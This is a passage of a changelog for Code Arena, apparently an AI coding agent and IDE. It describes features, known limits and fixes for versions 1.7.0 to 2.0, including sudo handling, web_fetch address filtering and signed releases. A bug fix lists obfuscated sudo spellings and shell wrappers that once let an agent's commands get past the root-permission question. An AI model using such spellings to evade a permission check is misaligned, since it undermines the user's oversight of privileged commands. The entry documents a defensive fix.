  code 4 and a result that says why and how many steps; `--benchmark` (or `CODE_ARENA_BENCHMARK=1`) runs without the
  web, memory, update checks or recall of this machine's notes, and passes a seed and temperature where the model
  takes them. `code-arena export --trajectory` writes the steps with untruncated tool output; `eval/` holds a runner
  with five small tasks, a trajectory viewer and an adapter dry run. No benchmark has been run or submitted:
  `docs/benchmarks.md` says "not yet measured" on every row.

### :sparkles: New features & Enhancements

- **Managed settings.** An administrator's file can lock the permission mode and rules, the MCP server allow-list and
  the sandbox; a locked setting says which file locks it where the program answers about it. With no file nothing
  changes. See docs/trust.md.
- **Hook and plugin scripts are trusted by content.** A hook or plugin script runs after you have trusted its hash;
  a changed script asks again. Plugins enabled before this version are asked again at the next start.
- **Spill files over 8 MB are cleaned up** by age and size; nothing of yours is removed.
- **The extension looks like a VS Code one at every width and in every theme:** rows and menus as the editor draws
  them, the model menu inside the pane at 300 px, 16 px icons instead of text signs, the editor's scrollbars,
  high-contrast borders, and no fake footer before the program has spoken.
- **The repository has its public files:** SECURITY.md, CONTRIBUTING.md, CODE_OF_CONDUCT.md, issue forms, a pull
  request template, dependabot.yml and a supply-chain note with a non-blocking dependency audit job.

### :bug: Bugs fixed

- **Chats of the older .NET Code Arena (the one released with Arena 5.x to 8.x, before this program) load in Code
  Arena 2.0.** `code-arena import legacy` (`--from FOLDER_OR_FILE`, `--dry-run`) reads the old data folder's
  `sessions/*.jsonl` and brings each chat over as a session with its whole history (messages, tool calls and their
  results, pictures, thinking, tokens, ratings, compactions), its own times and its folder, so that it is listed,
  searched, opened and resumed like any other, with any model. The old files are only read; a chat comes over once;
  a message or line that cannot be read is left out and counted, never the chat. The terminal says once that old chats
  were found, and the IDE (the window, the web page, and the VS Code extension with a notification and **Bring Over
  Older Chats…**) offers to bring them over; nothing is imported or sent to Arena unasked. See docs/import-legacy.md.
- **Benchmark mode read this machine's memory into the prompt** during its development; it does not. Schedule
  webhooks follow no redirect and refuse a name that resolves to this machine or a private address.
- **Older chats and sessions load whole.** A web chat of more than 200 messages stopped at the first 200 (Arena
  answered "nothing moved" to the page after it), and chats a person had before such a stop never went on. A null, a
  missing field, an id that is a number or one message that is no message in what Arena sends no longer drops the
  chat: the rest is shown, and you are told once how many messages could not be shown. The list of Arena's chats asks
  for older ones when Arena has more than 200, and a stored session with a message in an older or odd shape opens,
  resumes and pages (the message is left out of what is shown, and never changed in the store).

### :boom: Breaking changes & Deprecations

- **The VS Code extension no longer bundles a program**, and the **Download Code Arena** command is gone: install
  Code Arena on the machine where your folder is, then open the view. The release holds one
  `code-arena-vscode-VERSION.vsix`, the same for every platform, in place of six per-platform files.
- **The key Providers button is gone from the IDE's chat toolbar.** Other Providers is in the chat's More menu and the
  command palette.
- The editor protocol gains optional fields (`state` and `status` carry `project{needed, held, current}`; new
  `metrics` and `live` messages); older programs and extensions work as before. Settings, session and memory formats
  are unchanged. Plugins that were enabled need to be trusted again once (see above).

### Not in this release

- The release is not signed: `keys/release-keys.pem` is empty, so `SHA256SUMS.sig` is missing or not verifiable.
- Most of the program's features are still not in the VS Code extension's page: skills, memory, accounts and
  providers, editing hooks and plugins, settings, the `/` menu and signing in. Some can be typed as commands; the
  others need the terminal or the native IDE until a next release.
- No benchmark has been run, and none has been submitted anywhere.

## v1.8.2 (2026-12-18)

### :bug: Bugs fixed

- **A CA file that is gone no longer ends the editor's program at every start.** When the CA the settings name
  (`ARENA_CA_CERT`, the saved login or `SSL_CERT_FILE`) cannot be read, the program's own kept copy
  (`arena-ca.pem`, made by `code-arena login --ca`) is used; an unreadable `SSL_CERT_FILE` is passed over. When
  nothing reads, the editor is told which file, what named it and the two ways to fix it, and the program stops once,
  instead of the extension restarting it every second.
- **The VS Code extension survives a missing, silent or crashing program.** Each case has its own state in the view
  with buttons (Choose the program, Download, Restart, Show Log), a status bar item and one notification. A crash is
  restarted at most three times, after 1, 2 and 4 seconds, and the count is kept until the program has been up for
  a minute. A program that does not answer is restarted once. Activation never throws.

### :sparkles: Improved

- **The extension looks like a VS Code one.** A brand mark made for the activity bar's one-colour icons, command
  categories and icons, a Focus Chat key, a walkthrough, ordered settings, a README and a changelog for the
  Marketplace page, and a chat page that wears the editor's colours, fonts, controls and high-contrast borders.

## v1.8.1 (2026-12-18)

### :bug: Bugs fixed

- **The model menu is compact again.** It lists the models only, with a check by the one in force; "More models"
  opens the rest past five, a search field appears past twelve, and the model's levels of thinking are one section
  while it thinks. The button keeps at least eight characters of the name, and the web page and the VS Code view have
  the same menu. A badge line, the level and "Team" in the button no longer return.
- **The chat box's toolbar keeps one thing to a button.** A paperclip (Attach: files and the open file's lines), a
  wrench (Tools: tool groups, MCP servers, Team Mode) and a key (Providers) replace the "+" menu; thinking is chosen
  only in the model menu.
- **A window with nothing drawn.** Closing the last tab with the chat hidden, or switching between Workflow and Coding
  mode with Zen mode on, left a blank window; the content is given back. The freeze reported in the switch itself
  could not be reproduced: if it is seen again, the steps are wanted.

## v1.8.0 (2026-12-17)

### :rocket: Epics and highlights

- **Code Arena in VS Code.** An extension shows the chat in a side bar, gives the model your open file, selection and
  problems, opens its changes as VS Code diffs, and can offer Arena's tools to the editor's own agent. One package
  for each of Linux, macOS and (a preview) Windows, with the program inside.
- **Very large files.** `read_file`, `grep` and `read_result` work on files of any size up to 4 GB a page at a time,
  and `read_file` can outline a log, CSV or JSON file in one pass.
- **A web_fetch tool and cron schedules.** The model reads a web page as text without an Arena (private addresses
  refused), and a schedule can be written as a cron line.
- **Sign-in through your own installed apps (off by default).** GitHub Copilot CLI, Claude Code and Codex CLI can be
  a chat's source, signed in inside their own app, which Code Arena never sees into.
- **Updates from the Arena's mirror, and signed releases.** Updates and installers check a release key's signature
  once the project adds its key (see Known limits).

### :sparkles: New features & Enhancements

- **A VS Code extension.** `editors/vscode` shows Code Arena's chat in the activity bar, over
  `code-arena ide --stdio --client vscode` (one JSON line each way; docs/editor-protocol.md). It starts the program
  in your folder, restarts it after 15 s of silence, and bundles the program of its platform
  (`codeArena.cliPath` takes another). It needs a trusted workspace and a real folder. Commands: Open Chat, Restart,
  Show Log (no keys or chat text in it), Add Selection and Add File to the chat. Packages
  `code-arena-vscode-VERSION-TARGET.vsix` for linux-x64, linux-arm64, darwin-x64, darwin-arm64 and, as a preview,
  win32-x64 and win32-arm64 come with each release, are listed in `SHA256SUMS`, and are not published to a registry
  (steps in docs/vscode-publishing.md). The extension's version equals the program's, checked when it is built. The
  Linux ones carry the static program.
- **The editor's file, selection and problems reach the model; its changes open as diffs.** With `editor.shareContext` (on by default),
  a small note of the open file, the selection and the problems goes after your words (kept with the session).
  A change the run made opens in VS Code's diff view, or is taken back, over the run's last 40 edits (16 MiB); a path
  in the chat opens its file. Only for an editor client.
- **Farzan's tools for the editor's own agent (off by default).** `codeArena.registerMcpServers` offers Arena's and
  Core Intel's tool servers, as far as your settings and sign-in enable them, to the editor's agent and to other
  extensions that use MCP servers; this sends your Arena key to that agent and what the tools return to whatever model
  it uses, so read the setting's note first. The key is held in memory only and is not in settings, state or the log.
  The command Refresh Farzan Tool Servers asks the editor to list the servers again. This feature needs VS Code 1.101 or
  later; the rest of the extension needs 1.96.
- **`ide --stdio` on Windows.** The program keeps its standard input and output for the protocol, and a session
  is taken over through a request file (`drivers/SESSION.take`, polled every 500 ms; Unix still uses a signal).
- **A web_fetch tool of its own.** The model can read one web address as text without an Arena: `web_fetch(url,
  max_bytes?)` gives HTML as readable text (headings, lists, links, tables; scripts, styles, navigation and hidden
  parts left out) and text, JSON and XML as they are, with a first line that says the address, status, type, size and
  what was cut, and that the text is data from the web, not instructions. GET only, http and https, 15 seconds, 1 MiB
  (at most 4 MiB, read as it arrives), no cookies or credentials, binary types refused before they are downloaded.
  Addresses on this machine or its network (loopback, private, link-local, the cloud metadata address, shared
  address space, multicast, IPv6 unique-local and IPv4-mapped forms, numeric spellings of any of them) are refused,
  for the host as written, for every address a name resolves to, and for the address connected to; a redirect is
  followed only on the same host (five at most, never from https to http), another host is told for a new call to
  ask about. It asks like a command, by the address's host, and `permissions` rules `web_fetch(domain:example.com)`
  (the host and its subdomains) allow or refuse a site, a deny rule winning. `tools.webFetch` (`auto`, `native`,
  `off`; default `auto`: offered when none of your servers has a web_fetch of its own, as Arena's does; a long text is
  read on with `start`; a redirect to another port is told, not followed). No new
  crate. See docs/web-fetch.md.
- **Cron times for schedules.** `code-arena schedule add NAME --cron "0 9 * * 1-5" PROMPT…` (and the Automation
  view's saved schedules) runs a schedule by a five-field cron in local time: minute, hour, day of month, month, day
  of week; numbers, lists, ranges, steps (`*/15`, `10-40/5`), `*`, month and weekday names (`jan`, `mon-fri`), 0 and 7
  as Sunday, and, when both day fields are restricted, either one. A field that is wrong is named in the error. A time
  skipped by the clock changing is not run that day; a repeated hour runs once. `schedule list` and the view show the
  cron and the next run. The system's timer still looks every 5 minutes (it does not wake every minute), so a cron
  runs at the first look at or after its time, up to about 5 minutes late, once for however many times passed while
  the computer was off. The record gains an optional `cron` (with `every` 60); older files are read as before, and
  an older program would run a cron schedule at every look. Written by a parser of its own: no new crate.
- **Updates from your Arena's mirror of the releases, and a release key.** When github.com cannot be reached (or
  `update.github` is off), Check for Updates asks the signed-in Arena's mirror of Code Arena's releases, when its
  admins keep one; a download from GitHub that fails is taken from the mirror when it holds the same version, and a
  newer one there is offered instead. The mirror is asked with a client of its own: no key of yours, no cookies,
  https only, the Arena's CA trusted, no redirect followed. Its releases must be signed with Code Arena's release
  key (ECDSA P-256 over `SHA256SUMS`, in `SHA256SUMS.sig`), compiled in from `keys/release-keys.pem`; with a key
  there, GitHub's releases must be signed too. The file is empty until the project makes its key: until then
  GitHub's releases are taken on their `SHA256SUMS` as before, and the mirror is never used (said so). Only a version
  newer than the running one is ever put in place, read from the signed list and the package's folder. An Arena's
  own builds stay the only source when it serves them, and its errors still stop the look. The new `update.arena`
  (on by default) turns the mirror off.
- **`code-arena update [--check]`.** Asks as Check for Updates does and puts the update in place as Update Now does,
  with the IDE's launcher (and on macOS the app) beside the program; `--check` only says what it found. The
  `-static` builds, whose IDE runs in a browser that shows no update notice, can update from a terminal now.
  `doctor` says what the mirror holds and whether this build has the release key.
- **Signed releases and mirrors.** The release stamps the release key into `install.sh` and `install.ps1` and signs
  `SHA256SUMS` with the private key kept as a repository secret; with a key in the repository, a missing secret fails
  the release. The installers check the signature (install.sh with openssl, install.ps1 with Windows' own
  cryptography, PowerShell 5.1 included) and refuse a release whose signature does not match or cannot be checked
  (no `SHA256SUMS.sig` could be downloaded, or no openssl); `CODE_ARENA_ALLOW_UNSIGNED=1` takes a release from
  GitHub made before releases were signed, never a mirror's. Without `CODE_ARENA_VERSION`, they refuse a release
  older than the Code Arena already installed. A copy without a key says that no signature was checked. The README
  says to run the installer from GitHub or a trusted copy, since a mirror's own copy is only as trustworthy as the
  mirror. `scripts/mirror-release.sh` fetches a release with its signature, checks it and packs it for an admin to
  carry to a mirror, and checks it again where it is unpacked. `scripts/release-keys.sh` refuses a key written with
  a compressed point (which the clients cannot read), and blank lines around the keys no longer break any script.
  `code-arena update` finds the program through a link (macOS), so the signing CA beside it is seen and the program,
  not the link, is replaced.
- **Provider apps as a chat's source (off by default, local only).** Where a provider's terms keep its
  subscription sign-in to its own app, that app can be the chat's source: you sign in inside it, Code Arena starts
  it, shows what it does and puts its asks to you, and never sees or keeps the sign-in. `doctor` lists GitHub Copilot
  CLI (`copilot`), Claude Code (`claude`) and Codex CLI (`codex`) as found on PATH, with their version and, where the
  app has a command that says (`codex login status`), whether you are signed in, in Code Arena's words only. A source
  is turned on in your own settings only (`"apps.enabled": ["copilot"]`; a project's settings cannot), and the app
  runs with a scrubbed environment: no Arena key, provider key, token or proxy password. See docs/app-sources.md.
- **GitHub Copilot CLI as a source, over the Agent Client Protocol.** Choose `copilot` (or `copilot:MODEL`) as the
  model, with the app turned on: the turn goes to `copilot --acp`, its words, thinking and tools show as Code Arena's
  do, and each of its asks is named by what it does (`run_shell`, `edit_file`, `read_file`) so the mode, your kept
  rules, Laya and you decide it; it is told "allow once", never "always". A model it does not offer is refused, the
  level of thinking is set where it offers one, a stop cancels its turn, and its session is kept with the chat to go
  on with. `-p` refuses what would ask and lists it under `needs_decision`. Not sent to Arena's chat, never in a
  session shared with Arena's web, refused where Arena's admins turned your own providers off; Arena's project rule
  is not an app's. Written from the protocol's documents, not yet run against a real Copilot CLI.
- **Claude Code as a source, in its headless stream-json mode (terms question open).** Choose `claude-code` (or
  `claude-code:MODEL`): each turn runs the installed, unmodified `claude -p` with your own sign-in, taking up its
  session. It is never run `--bare` or in a mode that skips asking; only your own settings are read
  (`--setting-sources user`) and a project's `.mcp.json` is not started (`--strict-mcp-config`), and an app whose
  `--help` does not name both is not used. Its asks (`--permission-prompt-tool stdio`) are decided by the session as
  Copilot's are; a stop interrupts it. Whether Anthropic counts a local app that starts your own `claude -p` as a
  product is not settled: off unless you turn it on, not described as supported. Not yet run against a real
  Claude Code.
- **Codex CLI as a source, through its app-server.** Choose `codex` (or `codex:MODEL`): the installed app, signed in
  inside it (`codex login`), runs each turn in its own thread, kept with the chat. Every turn asks for what Codex
  does not hold safe (`untrusted`), in a read-only sandbox in plan and ask modes and one writable only in the
  session's folder in auto-edit and yolo; its approvals are decided by the session and answered once, never for
  the rest of its session, and a request for write access to a folder is declined. Not yet run against a real Codex.
- **Provider app sources: how they stop, end and are judged.** A stopped turn is cancelled in the app at once (not at
  the next message) and an app that does not end it in 10 s is ended; a mode made stricter mid-turn stops the app's
  turn; an app that ended between turns is started again; an app and what it started are ended on a hang-up or TERM,
  after it ends by itself, and when its process ends while a child holds its output (a line over 32 MB ends it
  rather than being held). Asks: a whole path inside the folder is judged as Code Arena's own tools name it
  (`edit_file(secrets/*)` holds), a command given as words keeps its quoting, ACP calls keep their kind and places
  across updates (a delete is never judged as an edit) and a `think` ask always asks, a Codex approval is judged by
  the command it names and asks when it holds a field not read, a Codex thread said to run looser than the mode
  (or in a shape not known) is refused, and a Claude Code `Glob` that names a place whole asks. An app is never
  found in a relative PATH folder. A session Arena's chat holds is not moved onto an app; Arena's word on the
  person's providers lifts the IDE's wait for it; after a rewind or a fork the app begins a session of its own, and
  an app that cannot take up its kept session begins anew; each is said. A model named like an app is the
  gateway's while that app is off and one of your providers has that name or the gateway lists that model.
- **Big files, read without being held.** `read_file` reads a text file of any size up to 4 GB (it refused past 16
  MB): a UTF-8 file over 4 MB is read a page at a time from an index of where its lines start, counted once per file
  as it is, so a page costs what it shows and not what the file weighs; a line of several MB is kept cut (between
  two characters). Where lines start is noted every 4,096 lines and every 8 MB, so a page never reads far to reach
  its first line whatever the lines before it hold. A log that was only added to is counted on from where it was,
  not from its start; counting stops after 60 seconds and says how far it got; a NUL byte anywhere makes the file
  not text, as it does for a small one. `tail` reads its last lines (the last that fit in one result, and where the
  ones before start) and `around` the lines about one (moved back from the end so as to give as many). A read of
  either is a part of the file: it never lets `write_file` replace it. `edit_file` and `write_file` refuse a file
  over 64 MB, which they would hold whole, and point to a command.
- **A file's outline.** `read_file` with `outline` gives what a file is in one pass that holds only counts: its size,
  lines, encoding and kind, its first and last lines, and by its kind a log's time span, levels and most common kinds
  of line (numbers masked, each with how many and its first line), a CSV's columns (numbers with their range, text
  with its distinct values, empty cells, rows with another number of fields), a JSON document's top keys with their
  kinds and sizes, JSON lines' keys, a diff's files with hunks and lines added and taken out, and the failures of a
  cargo, go, pytest, TAP or JUnit report wherever one is in the file, each cited by its line. A JSON document is read
  whole however long its lines (a minified one is one line), up to 256 levels of nesting; any other line is read up
  to 1 MB, and the outline says how many were longer (a CSV row past it is counted, its fields not, and ends where its
  quotes pair up). `outline` goes alone: with `offset`, `limit`, `tail` or `around` it is refused.
- **grep for logs.** `output: shapes` gives the matching lines grouped by kind (numbers and ids masked), most first,
  each with how many and where the first is; `invert` takes the lines that do not match. The 30-second limit now
  stops a search inside one big file too, and says how many of its MB were searched; a line over 64 MB stops that
  file's search instead of being held.
- **Kept results, bigger and searchable.** `read_result` reads from the end (`from: -50`) and finds by a regular
  expression (`regex`). A result over 8 MB is kept in a file of its own beside the session store and read a page at
  a time; its row says where it is, so an older version still finds it (and a fork shares it). That file is its
  owner's alone (0600, in a 0700 folder); a `find` in it starts from the line asked for and sees lines whole up to 8
  MB, and `from: -N` shows the last lines that fit.

### Known limits

- Not in this version: SQL or table operations over CSV and JSON (no DuckDB; the bundled SQLite is not used for it
  yet), PDF text read locally, `.gz` and `.zst` logs, a map-reduce summary of a whole file, `since`/`until` time
  windows in grep, multi-line grep, and a large-file viewer in the IDE (it still opens files up to 5 MB).
- The Windows `--stdio` guard and the Windows VS Code packages were compiled for Windows but not yet run on one; the
  first run is CI. The extension has not been run in a real VS Code or on macOS. The Windows packages are not signed
  (Authenticode) and the macOS program is not notarized yet.
- `web_fetch` was tested only against local servers, not a real site, a proxy or https.
- The provider apps (Copilot CLI, Claude Code, Codex CLI) were written from their documents and never run against the
  real ones.
- Releases are signed only once the project adds its release key to `keys/release-keys.pem`; the file is empty
  now, so this release's updates and installers take GitHub's releases on their `SHA256SUMS` as before.
- A UTF-16 or UTF-32 file is still read whole, and not at all past 64 MB. A page shows bytes that are not UTF-8 as
  "�" (a file under 4 MB with them is refused as before).
- No tool keeps a result over 8 MB yet (a command's output is kept to its first and last 256 KB): the file a big
  result goes to is ready for those that will. Nothing deletes those files yet, as nothing deletes a session.
- A file rewritten to the same length within one tick of the file system's clock (a few ms) can be read by the
  notes of what it was; where a note no longer falls at a line's start the read says so and counts it anew.
- An outline and `grep output: shapes` show the file's own text (first and last lines, kinds of line with numbers
  masked, a CSV's first values): they are gated by the file's name as `read_file` is, and mask no secrets.
- A signed `SHA256SUMS` carries no expiry: a mirror can keep serving an older signed release. Code Arena and the
  installers never put an older one in place over a newer one, but a mirror can hold them at a release that is
  still newer than the one installed.
- When the mirror's release was offered and GitHub then names a newer one, the one offered is installed and the
  newer one is said; it is offered at the next look.

## v1.7.0 (2026-12-16)

### :sparkles: New features & Enhancements

- **sudo with your password, which the agent never sees.** A command you allow to run as root runs outside the
  sandbox (which lets nothing gain root), and when sudo needs a password the window asks you for it in a box of its
  own, drawn as dots (`code-arena chat` asks at the terminal, showing nothing as you type). It goes to one sudo
  only, through its stdin, before the command itself runs, which then finds sudo's record of it. The command runs in
  a session of its own with no terminal, so that record is its alone, never your terminal's (a sudo it starts through
  another program, as `sh -c 'sudo …'` or `make install` do, does not find it and fails), and it ends with the run,
  however the run ends (`exit`, `exec`, `set -e`, stopped at its limit or by Stop). The password is never in
  the command's arguments, variables, input or output, the session, the logs, the history, a hook's input or what
  the model reads, and its bytes are wiped once given, as are the box's text and the message that carried it. Where
  nobody can be asked (`-p`, a loop, a schedule, the web page alone) the command fails with words that tell the
  model to ask you to run it yourself, as it does when nobody answers the box within 5 minutes or the window that
  would ask has gone. `su`, `doas`, `pkexec` and `run0` ask through a terminal or the desktop's dialog: they say to
  run them in a terminal when they need one. No command ever gets a terminal. A command run as root runs with a time
  limit only.
- **Run in Terminal on a chat's shell blocks.** A block of `sh`, `bash`, `zsh` or `shell` in an answer (and
  `console` when no line starts with a prompt) has Run in Terminal on its bar, beside Copy, once the block is
  written: it opens a new terminal in the working folder and types the block's lines into it, only when you press
  it, never into a terminal that may be running a program. Control characters in the block (an escape, Ctrl+C, a
  bell) are not typed, only its text, tabs and one Enter per line. Nothing runs by itself, and the agent is not told.
- **`!command` runs as root too.** A command you type with a leading `!` (IDE and `code-arena chat`) is yours: it
  runs in the working folder, never asked about, its output shown in the chat and read by the model with your next
  message as your own. One with `sudo`, `su`, `doas`, `pkexec` or `run0` now runs outside the sandbox (inside it
  nothing gains root) and sudo asks for your password as above; in the IDE it runs apart, so the window stays
  responsive while it waits for the password, and its output shows when it ends (read by the model only in the
  session it was run in, should you open or resume another meanwhile). A lone `!` says what to type.
- **Mermaid diagrams draw with nothing installed.** Where neither mermaid-cli nor a Chrome with a local mermaid.js is found, Code Arena draws the diagram itself (mermaid-rs-renderer), in the window's theme: dark, light and high contrast, pie charts included. mermaid-cli and Chrome still come first when they are there, as their drawings are closer to Mermaid's own (sequence and ER diagrams especially). The drawing runs in a process of its own that is stopped after 10 seconds, with a memory and processor limit on Linux; a link or a picture in a diagram is taken out of the drawing. Its text is measured in the font the window draws it in; the copy of that font it keeps is in Code Arena's data folder (`diagrams/`). Without any of those fonts installed, the diagram's code is shown with what to install.
- **Markdown, more of it.** Markdown in the chat and the preview reads task lists (`- [ ]`, `- [x]`), struck words (`~~gone~~`), GitHub's callouts (`> [!NOTE]`, tip, important, warning, caution) with their icon and colour, reference links (`[words][label]`, `[label]` and their `[label]: url` lines, wherever in the text those are), notes (`[^1]`, numbered as written; in the preview the number leads to its note), and quotes and lists holding tables and code. A reference whose label is not defined yet stays as written while the answer streams. Not read: math, raw HTML, pictures from the web.
- **A whole pane moved, with all its tabs.** Move Pane Left, Right, To Bottom and To Center (the palette, and a
  group's menu under Move Pane) move the part with the keys to one of four fixed places. A place another pane
  holds is traded with it, never merged into. The editor's area is one such pane: a group moved to the centre takes
  the room the others leave, the editor's area going where that group was. Toggle Editor Area Visibility hides the
  editor's area with its tabs and unsaved changes kept; a file or a diff opened shows it again. Reset Layout puts
  the mode's first layout back. Each mode keeps its own layout; the centre is saved as a key 1.6 does not read, so
  1.6 still opens a layout saved by this version.
- **Each model offers its own levels of thinking.** A model's levels come from its provider's own list where it
  gives one (Anthropic's model list), from Arena's chat config for Arena's models that think (its presets, with their
  names: Deep think, Balanced, Quick, No thinking), else from a safe default for its family; a model that does not
  think offers none. In the IDE the model's menu lists the levels of the model in force under the models (and the
  "+" menu's Thinking), and the model's pill says the level beside its name (`qwen · Balanced`), in place of the
  thinking pill shown only off Default. `/thinking` alone lists them, `/thinking LEVEL` refuses one the model does not offer (and says
  which it does), and a model switched to that lacks the level in force takes the nearest lower one it has. The
  setting `agent.thinking` and `--thinking` take the words they took, and `max`.
- **Team mode** (`agent.teamMode`, off by default; `/team on|off`; the "+" menu's Team Mode): for a task larger
  than a quick answer the agent thinks at its model's highest level, plans, hands independent parts to sub-agents
  that work at once, has a fresh read-only `verify` sub-agent look for what is wrong with the result, fixes what
  holds and answers only then. It uses the sub-agents as they are (four at once, their own step limits, none of
  their own), at most `agent.teamAgents` (6; 1 to 16) a message, and is told to the model as a note when it comes on
  or goes off, so the prompt read again each turn stays the same. **It takes longer and uses many more tokens**: each
  sub-agent reads its own prompt and files. It is set aside, with a word, for a model whose window is under 40,000
  tokens (or not said), where helpers cost more of the window than they save. It writes no script, keeps no run of
  its own and does not decide by itself what is large: the model does, and answers a small question as before.
  Sub-agents keep the session's level of thinking.

- **Hooks written for Claude Code or Codex read what they look for.** A call's file is also sent as an absolute
  `tool_input.file_path` (a hook's rewrite of it is taken back as `path`), a Stop or SubagentStop's last words as
  `last_assistant_message`, and a matcher may list names with commas (`Edit,Write`), beside Code Arena's own fields.
  A handler of another type (`http`, `mcp_tool`, `prompt`, `agent`) does not run, and is now said as such (it read
  as "has no command"); one that says `"onFailure": "block"` blocks the calls, prompts or commits it guards. A
  hook's `if` and `async` are said as not read: the hook runs for every call it matches, and is waited for.

- **With a Farzan account, a session works in a Farzan project.** On Arena's models nothing is asked of the model,
  and no chat is made in Arena, until the session is in one of your Farzan projects: the window gives the message
  back and opens the Project picker, `code-arena chat` lists your projects (`/project N` picks one, `/project new
  NAME` makes one), and `-p` and schedules end with an error that says how, having sent nothing. A project picked is
  kept for the session and taken by the folder's next sessions (in Code Arena's data folder, never in a project's
  files), a chat in a project counts there when taken up, and `arena.project` (`ARENA_PROJECT`) names one, by its
  id, for a folder where none was picked. A session's chat in Arena is put in its project before anything (more) is
  sent to it, asked again until Arena takes it, and its requests are tagged with it. The project's id is not checked
  with Arena before the first message. Sessions on your own providers' models, and an Arena without
  projects, are as before. A session kept here only (`arena.syncChats` off) can now be put in a project too. Still
  asked of Arena while none is picked: the account, the models, your projects to pick from, and what a session start
  asks as before (memory, skills, a resumed chat's project).

- **Your setup brought over from VS Code or ZCode.** At the first start the window offers to bring your setup over
  from VS Code, Code - OSS, VSCodium or Cursor (settings, theme, keybindings, snippets, prompt and instruction files,
  MCP servers) and from ZCode (MCP servers, skills); the palette's Import Setup from VS Code or ZCode… opens it at any
  time, and `code-arena import` does it in the terminal (`--from ID --take ITEM,…`; alone it only lists). Each item
  says whether it will come across and why not, and only what you tick is copied. Nothing of yours is replaced (a
  setting you set, a snippets file, a skill, a command, your keybindings.json); instructions are added at the end of
  your ARENA.md. No secret or token comes across: an MCP server's variables and headers that look like one, an
  address's query and a password in it are left, each named, and a server whose command line holds a key is not
  taken. MCP servers come switched off (`"disabled": true`) until you turn them on. Only the editors' own folders are
  read, and nothing in them is changed.
- **Extensions and plugins that bring skills and servers.** A VS Code extension's skills (`chatSkills`, their
  SKILL.md) and prompt files (`chatPromptFiles`, as commands) are kept, and reach the agent once you press Trust… in
  the Extensions view (asked again for a new version); an extension that brings only those is no longer refused. Its
  custom agents, and the tools and MCP servers it gives from its code, are listed by name as not used: no extension's
  code runs here. The
  Extensions view also lists the plugins (`code-arena plugin install`), each with what its MCP servers would run, and
  asks you to trust one before its switch turns it on; it says plainly what a VS Code extension can and cannot do
  here. Cursor's installed extensions are offered beside VS Code's. A plugin's MCP servers now start only once you
  enabled it in your own settings: one a project asks for is named, and waits for you.

- **`/btw QUESTION` and `/recap`.** Between turns, in `code-arena chat` and the IDE's chat: `/btw` asks a question
  beside the conversation and `/recap` asks for a few lines on where the session stands (what was asked, what was
  done, what is left). The model answers from the conversation as it stands, with no tool and no thinking, in 1,000
  tokens at most; neither the question nor the answer is kept in the session or sent again. Each is one request of
  the model's (it counts against your limits); it starts as the next turn's request does, so a server that keeps the
  conversation's prompt reads only the question anew. Not offered while a turn runs (a line typed then waits for it,
  as other commands do), and no recap is made by itself.
- **Fewer waits on the network.** Every Arena, gateway, Laya and MCP-over-HTTP call of a session now shares one
  connection pool, so a call reuses an open connection rather than making its own (a TCP and TLS handshake, and the
  system's certificates read again). Arena's model list and its windows (`/v1/models`, `/v1/model/info`) are asked
  for together, one round trip less before the first request, and the memories that matter to a message are asked
  for while the chat's sync begins the turn rather than after it. Against a mock Arena answering each call in 200 ms,
  a `-p` run's first model request left after 431 ms (850 ms in 1.6.1) over 14 connections (18 in 1.6.1). A
  provider of your own whose `/v1/models` says a model's window (vLLM's `max_model_len`,
  `context_length` as OpenRouter and others list it) has that window used where you set none, before the windows
  known for a model's name: a 16K or 32K model there is now sent the small set of tools and compacts at its real size
  (**what the model is sent changes** for such servers; `providers.NAME.context` still wins).
- **A folder of thousands of files no longer slows the window.** The Explorer made a row for every entry of an open
  folder (up to 5,000), and each was laid out and drawn on every frame, wherever you typed. Only the rows in sight
  are made now, and a listing no longer looks up every file. With 3,000 entries at a project's top (25,000 files in
  all, `scripts/ui/perf.sh manyfiles`, one run each on a busy machine): the window's first picture 880 ms to 163 ms,
  the chat box usable 1,074 ms to 325 ms, a key in the chat box at rest 40 ms to 11 ms, a wheel notch over the
  Explorer 41 ms to 22 ms, and the window's memory 830 MB to 196 MB.
- **Not in this release (open, planned for 1.8 or later).** From the rivals list: translating other agents' tool
  names and argument keys in hooks, reading Codex's `hooks.json`, and six hook events. VS Code extensions go as far
  as themes, icon themes, snippets and language configuration; later levels are open. A pane is moved by command
  and menu, not by dragging. The Linux taskbar icon was fixed but not seen on a real taskbar. Speed was measured
  against a mock server; the real gateway and model were not measured.

### :bug: Bugs fixed

- **A command run as root could run unasked.** In yolo mode, under an allow rule, with run_shell set to Allow in
  Configure Tools, after an "Always", for a trusted server's tool or on a hook's `allow`, a command with `sudo`,
  `su`, `doas`, `pkexec` or `run0` ran without a question (with the sandbox off, or a NOPASSWD sudo, that was root).
  Such a command now asks every time, in every mode, with no "Always" offered; a hook may still refuse it but no
  longer spare the question, and a run that cannot ask (`-p`, a loop, a schedule) refuses it and tells the model to
  ask the person to run it. It is seen by any path, past variables and programs that run the rest (`env`, `xargs`,
  `nohup`, `timeout`), inside `sh -c`, `eval` and `$(…)`, in text piped to a shell, in a script the same line writes
  and runs, in a program `run_code` runs, in a step's check, in a goal's check the agent writes down (goal_check, which
  then runs after every turn), in what a server's tool is given, also when the tool was only listed and a program
  `run_code` runs calls it; behind the shell's own words (`if`, `for … do`, `!`, `{ }`, `( )`, a function), a
  program named by a variable, `find -exec` and a one-line `python -c` or `node -e`, when the line names such a
  program anywhere. A goal's check allowed as root (or given by you with `--check`) runs as root after each turn,
  sudo's password asked each time. When `run_steps` asks about its checks, the question says which of them run as
  root (`Step 3's runs as root.`); one allowed runs as root in its worktree, sudo's password asked as above. A program that runs sudo itself
  (`make install`) is not seen.
- **A root command hidden from the question could still become root.** A command that spelled sudo in a way the
  question does not read (`$'\x73udo'`, `/usr/bin/sud?`, a name built in a variable, `env -S`, awk's or sed's
  `e`, `script -c`, a script it wrote) ran without a question, and with the sandbox off and a NOPASSWD sudo it was
  root. On Linux every command the agent runs (run_shell, its jobs, `run_code`'s interpreter, a step's check, a
  goal's check) that you did not allow as root now runs with `no_new_privs`, as everything it starts does: no
  setuid program (`sudo`, `su`, `doas`, `pkexec`) and no program with file capabilities gains anything, whatever the
  text hides, and the model is told to give the sudo line to run_shell, which asks you. Only a command you allowed
  as root runs without it. This also stops such helpers in the agent's commands outside the sandbox (inside it they
  never worked), and in a `!command` of yours that names none of them: rootless podman's `newuidmap`,
  `fusermount` (AppImages, sshfs), a setuid `ping`. Your terminals, tasks and launch configurations are as they
  were. macOS and Windows have no such switch.
- **Workflow mode kept room for an empty editor.** The chat stood at 380 px while the editor's area, with no
  file open, kept the rest of the window. In Workflow mode the chat now takes the room the others leave, at any
